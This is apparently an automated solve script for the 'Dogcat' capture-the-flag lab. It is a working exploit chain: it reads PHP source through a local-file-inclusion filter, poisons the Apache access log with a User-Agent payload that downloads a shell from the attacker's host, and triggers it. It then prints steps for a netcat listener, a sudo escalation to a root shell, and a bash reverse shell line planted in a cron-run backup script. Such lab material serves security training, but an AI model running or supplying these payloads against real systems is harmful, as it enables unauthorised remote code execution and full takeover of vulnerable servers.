#!/usr/bin/env python3
"""
Dogcat THM - Automated solve script
Requires: target in /etc/hosts, attacker IP reachable
"""
import requests
import base64
import subprocess
import sys
import re

TARGET = "http://dogcat.thm"
ATTACKER_IP = "192.168.131.1"
SHELL_PORT = 4444
HTTP_PORT = 4445

def php_filter_read(resource):
    """Read file via PHP base64 filter"""
    url = f"{TARGET}/?view=php://filter/convert.base64-encode/resource={resource}"
    r = requests.get(url)
    # Extract base64 from HTML
    match = re.search(r'Here you go!(.+?)<', r.text, re.DOTALL)
    if match:
        b64 = match.group(1).strip()
        return base64.b64decode(b64).decode()
    return None

def poison_log():
    """Inject PHP shell download via User-Agent"""
    payload = f"<?php file_put_contents('shell.php', file_get_contents('http://{ATTACKER_IP}:{HTTP_PORT}/shell.php')); ?>"
    headers = {"User-Agent": payload}
    url = f"{TARGET}/?view=/dog/../../../../var/log/apache2/access.log&ext="
    requests.get(url, headers=headers)

def main():
    print("[*] Reading source via PHP filter...")
    index_src = php_filter_read("cat/../index")
    print(index_src[:500])

    print("[*] Starting HTTP server for shell...")
    # python3 -m http.server 4445 in background

    print("[*] Poisoning Apache log...")
    poison_log()

    print("[*] Triggering shell download...")
    requests.get(f"{TARGET}/shell.php")

    print("[*] Catch shell with: nc -lvnp 4444")
    print("[*] Then: sudo env /bin/sh")
    print("[*] Then: echo 'bash -i >& /dev/tcp/192.168.131.1/4444 0>&1' > /opt/backups/backup.sh")
    print("[*] Catch host root shell on another nc listener")

if __name__ == "__main__":
    main()